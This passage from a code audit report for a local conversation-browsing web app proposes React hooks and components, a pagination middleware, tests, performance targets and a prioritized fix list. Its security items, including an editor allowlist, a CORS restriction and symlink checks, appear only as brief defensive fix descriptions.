  React.useEffect(() => {
    return () => {
      if (rafId.current) cancelAnimationFrame(rafId.current);
    };
  }, []);

  return (
    <div
      ref={cardRef}
      className={cn(
        "group/spotlight relative overflow-hidden rounded-xl border border-border-subtle bg-card text-text-main shadow-xs transition-colors duration-200 hover:border-accent-blue/30",
        className,
      )}
      onMouseMove={handleMouseMove}
      onMouseLeave={handleMouseLeave}
      {...props}
    >
      <div
        className="pointer-events-none absolute -inset-px rounded-xl opacity-0 transition-opacity duration-300 group-hover/spotlight:opacity-100"
        style={{
          background: `radial-gradient(${radius}px circle at var(--mouse-x, -1000px) var(--mouse-y, -1000px), ${color}, transparent 80%)`,
        }}
      />
      <div className="relative z-10">{children}</div>
    </div>
  );
}

export default CardSpotlight;
```

- **Why this fix is the best option:** Seamlessly handles React 19 forwarded refs and throttles style writes using `requestAnimationFrame`.
- **Risk of the change:** None.
- **Verification:** Hover cards on HomePage; pass a custom `ref` and verify the spotlight effect remains active.

---

## 4. Cross-File Refactors (DRY and Componentization)

### 4.1 Cross-Cutting Refactor 1: Unified Clipboard Action Hook

- **Duplication Locations:**
  - `client/src/pages/HomePage.jsx:86-105`
  - `client/src/pages/TranscriptPage.jsx:110-125`
  - `client/src/pages/ArtifactsPage.jsx:155-163`
  - `client/src/pages/SkillsPage.jsx:144-151`
  - `client/src/components/conversations/ProjectsView.jsx:128-135`
  - `client/src/components/settings/StorageBreakdownTab.jsx:117-127`
  - `client/src/components/settings/SettingsPrimitives.jsx:126-136`
  - `client/src/components/skills/SkillCard.jsx:40-63`
  - `client/src/components/artifacts/ArtifactCard.jsx:50-59`
  - `client/src/components/ui/ModernCodeBlock.jsx:56-64`
  - `client/src/components/common/ErrorBoundary.jsx:30-40`
- **Proposed Helper:** Upgrade `client/src/hooks/useClipboardAction.js` to support local fallback for non-secure HTTP contexts and automatic unmount timer cancellation:

```javascript
// client/src/hooks/useClipboardAction.js
import * as React from "react";
import { useToast } from "../components/ui/toast.jsx";

export function useClipboardAction(options = {}) {
  const { timeout = 2000 } = options;
  const { showSuccess, showError } = useToast();
  const [copiedId, setCopiedId] = React.useState(null);
  const timerRef = React.useRef(null);

  React.useEffect(() => {
    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, []);

  const copy = React.useCallback(
    async (text, successTitle = "Copied to clipboard", entityId = null) => {
      if (!text) return false;
      try {
        if (navigator.clipboard?.writeText) {
          await navigator.clipboard.writeText(text);
        } else {
          const textarea = document.createElement("textarea");
          textarea.value = text;
          textarea.style.position = "fixed";
          textarea.style.opacity = "0";
          document.body.appendChild(textarea);
          textarea.select();
          document.execCommand("copy");
          document.body.removeChild(textarea);
        }

        showSuccess(
          successTitle,
          text.length > 60 ? `${text.slice(0, 60)}…` : text,
        );
        if (entityId) {
          setCopiedId(entityId);
          if (timerRef.current) clearTimeout(timerRef.current);
          timerRef.current = setTimeout(() => setCopiedId(null), timeout);
        }
        return true;
      } catch (err) {
        showError("Clipboard Error", "Failed to copy to clipboard");
        return false;
      }
    },
    [showSuccess, showError, timeout],
  );

  return { copy, copiedId };
}

export default useClipboardAction;
```

- **Call-Site Migration:** In all 11 components, replace local `navigator.clipboard.writeText` boilerplate with `const { copy, copiedId } = useClipboardAction();`.

---

### 4.2 Cross-Cutting Refactor 2: Accessible `SettingsSwitchRow`

- **Duplication Locations:**
  - `client/src/components/settings/ReadingDefaultsTab.jsx:80-84, 142-146, 153-158`
  - `client/src/components/settings/PollingPerformanceTab.jsx:58-62, 76-80`
- **Proposed Component:** Add `SettingsSwitchRow` to `client/src/components/settings/SettingsPrimitives.jsx`:

```jsx
// client/src/components/settings/SettingsPrimitives.jsx
export function SettingsSwitchRow({
  icon: Icon,
  label,
  description,
  checked,
  onCheckedChange,
  disabled = false,
  className,
}) {
  const switchId = React.useId();

  return (
    <div
      className={cn(
        "py-3.5 flex flex-col sm:flex-row sm:items-center justify-between gap-3 text-xs first:pt-1 last:pb-1 border-b border-border-subtle/50 last:border-b-0",
        className,
      )}
    >
      <div className="space-y-0.5 pr-2 min-w-0 flex-1">
        <label
          htmlFor={switchId}
          className="text-xs font-semibold text-text-main flex items-center gap-1.5 cursor-pointer"
        >
          {Icon && <Icon className="h-3.5 w-3.5 text-accent-blue shrink-0" />}
          <span>{label}</span>
        </label>
        {description && (
          <p className="text-[11px] text-text-muted leading-relaxed">
            {description}
          </p>
        )}
      </div>

      <div className="shrink-0 self-start sm:self-auto">
        <Switch
          id={switchId}
          aria-label={label}
          checked={checked}
          onCheckedChange={onCheckedChange}
          disabled={disabled}
        />
      </div>
    </div>
  );
}
```

- **Call-Site Migration:** Replace repetitive `<SettingsRow><Switch ... /></SettingsRow>` across all settings tabs with `<SettingsSwitchRow label="..." checked={...} onCheckedChange={...} />`.

---

### 4.3 Cross-Cutting Refactor 3: Centralized Backend Pagination Middleware

- **Duplication Locations:**
  - `server/src/controllers/conversationController.js:17-33`
  - `server/src/controllers/searchController.js:21-40`
  - `server/src/controllers/skillController.js:23-39`
- **Proposed Middleware:**

```javascript
// server/src/middleware/validatePagination.js
export function validatePagination(defaultPageSize = 20) {
  return (req, res, next) => {
    const { page, pageSize } = req.query;
    if (
      page !== undefined &&
      (!Number.isInteger(Number(page)) || Number(page) < 1)
    ) {
      return res.status(400).json({
        error: {
          message: "Invalid query parameters: page must be an integer >= 1",
          code: "INVALID_QUERY_PARAMS",
        },
      });
    }
    if (
      pageSize !== undefined &&
      (!Number.isInteger(Number(pageSize)) ||
        Number(pageSize) < 1 ||
        Number(pageSize) > 100)
    ) {
      return res.status(400).json({
        error: {
          message:
            "Invalid query parameters: pageSize must be an integer between 1 and 100",
          code: "INVALID_QUERY_PARAMS",
        },
      });
    }
    req.pagination = {
      page: page ? Number(page) : 1,
      pageSize: pageSize ? Number(pageSize) : defaultPageSize,
    };
    next();
  };
}
```

Mount in `server/src/routes/api.js`:

```javascript
router.get("/conversations", validatePagination(20), listConversations);
router.get("/search", validatePagination(20), searchConversations);
router.get("/skills", validatePagination(20), listSkills);
router.get("/artifacts", validatePagination(24), listArtifacts);
```

---

## 5. Test and Verification Plan

### Commands to Run

```bash
# 1. Run ESLint across entire codebase
npm run lint

# 2. Run backend test suite (30 files, Vitest)
npm test

# 3. Build frontend bundle and verify chunk sizes
npm run build

# 4. Preview built client production bundle
npm run preview
```

### New Tests to Add

#### Test File 1: `client/src/hooks/__tests__/useSettings.test.jsx`

```javascript
import { describe, it, expect, beforeEach } from "vitest";
import { renderHook, act } from "@testing-library/react";
import { useSettings } from "../useSettings.js";

describe("useSettings synchronized store", () => {
  beforeEach(() => {
    window.localStorage.clear();
  });

  it("synchronizes updates across multiple hook consumers in the same tab", () => {
    const { result: hookA } = renderHook(() => useSettings());
    const { result: hookB } = renderHook(() => useSettings());

    expect(hookA.current.settings.pageSize).toBe(15);
    expect(hookB.current.settings.pageSize).toBe(15);

    act(() => {
      hookA.current.updateSetting("pageSize", 50);
    });

    expect(hookA.current.settings.pageSize).toBe(50);
    expect(hookB.current.settings.pageSize).toBe(50);
  });
});
```

#### Test File 2: `client/src/components/ui/__tests__/CountUp.test.jsx`

```javascript
import { describe, it, expect } from "vitest";
import { render, screen } from "@testing-library/react";
import * as React from "react";
import { CountUp } from "../CountUp.jsx";

describe("CountUp Component", () => {
  it("renders target number immediately when duration is 0 without displaying NaN", () => {
    render(<CountUp to={42} duration={0} prefix="$" />);
    expect(screen.getByText("$42")).toBeDefined();
  });
});
```

#### Test File 3: `server/tests/searchServiceDirBug.test.js`

```javascript
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import fs from "node:fs";
import path from "node:path";
import os from "node:os";
import Database from "better-sqlite3";
import { searchConversations } from "../src/services/searchService.js";

describe("searchConversations directory root handling", () => {
  let tempDir;
  let db;

  beforeEach(() => {
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), "agy-search-test-"));
    db = new Database(":memory:");
    db.exec(`
      CREATE TABLE conversation_summaries (
        conversation_id TEXT PRIMARY KEY,
        title TEXT,
        preview TEXT,
        step_count INTEGER,
        last_modified_time INTEGER,
        workspace_uris TEXT,
        project_id TEXT,
        app_data_dir TEXT,
        nesting_depth INTEGER,
        parent_conversation_id TEXT
      );
    `);
  });

  afterEach(() => {
    db.close();
    fs.rmSync(tempDir, { recursive: true, force: true });
  });

  it("does not throw EISDIR when rootDir is passed", () => {
    expect(() => {
      searchConversations(db, "test", { rootDir: tempDir });
    }).not.toThrow();
  });
});
```

### Before/After Performance Measurements

| Metric                           | Target                  | How to Measure                                 | Success Criteria                                                                           |
| -------------------------------- | ----------------------- | ---------------------------------------------- | ------------------------------------------------------------------------------------------ |
| **Production Bundle Size**       | `index-*.js` chunk      | `npm run build`                                | Decrease from **703 kB** to **< 520 kB** by removing redundant `motion` library            |
| **Settings Page Chunk**          | `SettingsPage-*.js`     | `npm run build`                                | Decrease from **397 kB** to **< 100 kB** by lazy-loading Recharts in `StorageBreakdownTab` |
| **Cumulative Layout Shift**      | Route Transitions       | Chrome DevTools Performance Panel / Lighthouse | CLS drops to **0.00**; `<Sidebar>` never unmounts during route changes                     |
| **Search Request Cancellations** | Typing in `SearchModal` | Chrome DevTools Network Tab                    | Stale requests show `(canceled)` status when new characters are typed                      |

### Regression Checklist

- [ ] **Home Page:** Verify KPI counters load; hero search input opens `SearchModal` with typed text.
- [ ] **Conversations Page:** Switch between "Conversations" and "Projects" tabs. Verify "Copy Resume" copies `agy --conversation <id>`.
- [ ] **Search Modal:** Press `⌘K` (or `Ctrl+K` on Linux/Windows). Type "agent". Press `ArrowDown` to highlight the 2nd result. Press `Enter` to open.
- [ ] **Transcript View:** Open a multi-turn conversation. Scroll up and down rapidly; verify no card overlap or jitter. Click "Thought Details" to expand thoughts.
- [ ] **Artifacts Page:** Open an artifact. Verify markdown renders formatted headings, code blocks highlight syntax, and TOC links jump smoothly without opening blank tabs.
- [ ] **Skills Page:** Click "Copy Trigger"; verify `/command` is in clipboard. Click "Open in Editor"; verify only recognized code editors launch.
- [ ] **Settings Page:** Toggle "Hide Subagents". Open `SearchModal`; verify the filter immediately shows "Root Sessions Only" without reloading.

### Definition of Done

- All 35 identified issues are addressed.
- `npm run lint` passes with 0 errors and 0 warnings.
- `npm test` passes all 30 server test suites with 0 stderr `EISDIR` errors.
- `npm run build` succeeds with zero chunks exceeding 500 kB.
- Client tests are configured and pass via `npm --prefix client test`.

---

## 6. Prioritized Action Plan

### Wave 1: Critical Security & Crash Fixes (P0)

- [ ] **ISS-001 & ISS-019 (`skillController.js` & `skillService.js`):** Add editor allowlist to prevent RCE; return `success: false` on caught exceptions.
- [ ] **ISS-002 (`operationsController.js` & `operationsService.js`):** Strip arbitrary `terminalCommand` from HTTP payload; enforce server-configured terminal binaries.
- [ ] **ISS-003 (`app.js`):** Restrict wildcard CORS to localhost loopback origins.
- [ ] **ISS-004 (`searchService.js`):** Pass `paths.projectsJson` to `loadProjectsJson`, fixing `EISDIR` crash.
- [ ] **ISS-005 (`App.jsx`):** Decouple `QueryClient` instantiation from settings memoization to protect the query cache.

### Wave 2: Architecture, Layout & Core Bugs (P1)

- [ ] **ISS-006 (`skillService.js` & `artifactService.js`):** Add `fs.realpathSync` to prevent symlink traversal outside designated roots.
- [ ] **ISS-007 (`operationsService.js`):** Add registered `projects.json` workspaces to `validateDirectoryAccess` to support external disk partitions.
- [ ] **ISS-008 (`useSettings.js`):** Migrate `useSettings` to `useSyncExternalStore` for intra-tab state synchronization.
- [ ] **ISS-009 (`App.jsx` & `AppLayout.jsx`):** Relocate `<React.Suspense>` into `<AppLayout>` around `<Outlet />`.
- [ ] **ISS-010 (`client/package.json` & `typewriter-effect.tsx`):** Convert to `.jsx`, unify on `framer-motion`, and remove `motion` package.
- [ ] **ISS-012 (`TranscriptPage.jsx`):** Fix TanStack Virtual `scrollMargin` and add `getItemKey`.
- [ ] **ISS-013 (`SearchModal.jsx`):** Add `AbortController` cancellation and keyboard arrow navigation.
- [ ] **ISS-014 (`EntityCard.jsx` & `ConversationCard.jsx`):** Add accessible button roles and Enter/Space keyboard handlers.
- [ ] **ISS-015 (`ConversationsPage.jsx` & `SkillsPage.jsx`):** Correct resume CLI command to `agy --conversation` and fix SkillsPage clipboard writes.
- [ ] **ISS-016 (`client/package.json`):** Configure Vitest + `@testing-library/react` for the client.

### Wave 3: Maintainability, Performance & DRY Cleanups (P2)

- [ ] **ISS-011 (`systemService.js`):** Convert `getStorageBreakdown` to asynchronous filesystem traversal.
- [ ] **ISS-017 (`systemService.js`):** Acquire writable database connection for `VACUUM;`.
- [ ] **ISS-018 (`operationsController.js`):** Forward `spawnFn` dependency injection to prevent rogue host process launches during test runs.
- [ ] **ISS-020 (`SettingsPrimitives.jsx`):** Introduce `SettingsSwitchRow` with accessible `htmlFor` label bindings.
- [ ] **ISS-021 (`CountUp.jsx`):** Handle `duration <= 0`, stale closures, and `prefers-reduced-motion`.
- [ ] **ISS-022 (`StorageBreakdownTab.jsx`):** Correct Recharts 3 click event payload mapping (`entry.payload.id`).
- [ ] **ISS-023 (`SleekMarkdownReader.jsx`):** Fix heading slug generation and sanitize markdown links.
- [ ] **ISS-024 (`CardSpotlight.jsx`):** Support React 19 forwarded refs and throttle mousemove via `requestAnimationFrame`.
- [ ] **ISS-025 (`useSettings.js`):** Enforce schema validation on imported settings JSON.
- [ ] **ISS-026 (`ConversationsPage.jsx` & `HomePage.jsx`):** Handle query error states explicitly with retry buttons.
- [ ] **ISS-027 (`eslint.config.js`):** Configure `eslint-plugin-react-hooks`.
- [ ] **ISS-028 (`App.jsx`):** Honor `settings.defaultLandingPage` in router index route.

### Wave 4: Polish & Minor Edge Cases (P3)

- [ ] **ISS-029 (`app.js`):** Add `['/api', '/api/*']` route guard.
- [ ] **ISS-030 (`operationsService.js`):** Use `String.prototype.replaceAll` for template substitutions.
- [ ] **ISS-031 (`systemService.js`):** Use atomic file rename for `hub-config.json` writes.
- [ ] **ISS-032 (`ModernCodeBlock.jsx`):** Reset collapse state when code length shrinks.
- [ ] **ISS-033 (`index.html` & `index.css`):** Unify font preload paths and delete duplicate fonts in `src/assets/fonts`.
- [ ] **ISS-034 (`BootScreen.jsx`):** Use `sessionStorage` to show boot screen only once per session; honor `animationsEnabled`.
- [ ] **ISS-035 (`SearchModal.jsx` & `ArtifactPreviewModal.jsx`):** Add Radix dialog descriptions.

---

## 7. Limitations

1. **Client Automated Test Execution:** Because `client/package.json` lacks a test runner and has 0 test files, frontend unit and component regressions could not be verified via automated test runs; they were verified via source-code tracing and Vite production build analysis.
2. **End-to-End Suite Absence:** No Playwright or Cypress suite is configured in the repository. Testing of modal transitions, full-text search debounce timing, and local storage synchronization across multiple browser tabs relied on static code analysis and manual browser verification.
3. **Operating System Specifics:** Host terminal spawning (`ptyxis`, `gnome-terminal`, `konsole`, `cmd.exe`) and directory revealers (`open`, `explorer`, `xdg-open`) vary by host OS. Verification was performed on Linux; behavior on Windows and macOS was verified against platform specifications and Node.js `child_process` documentation.
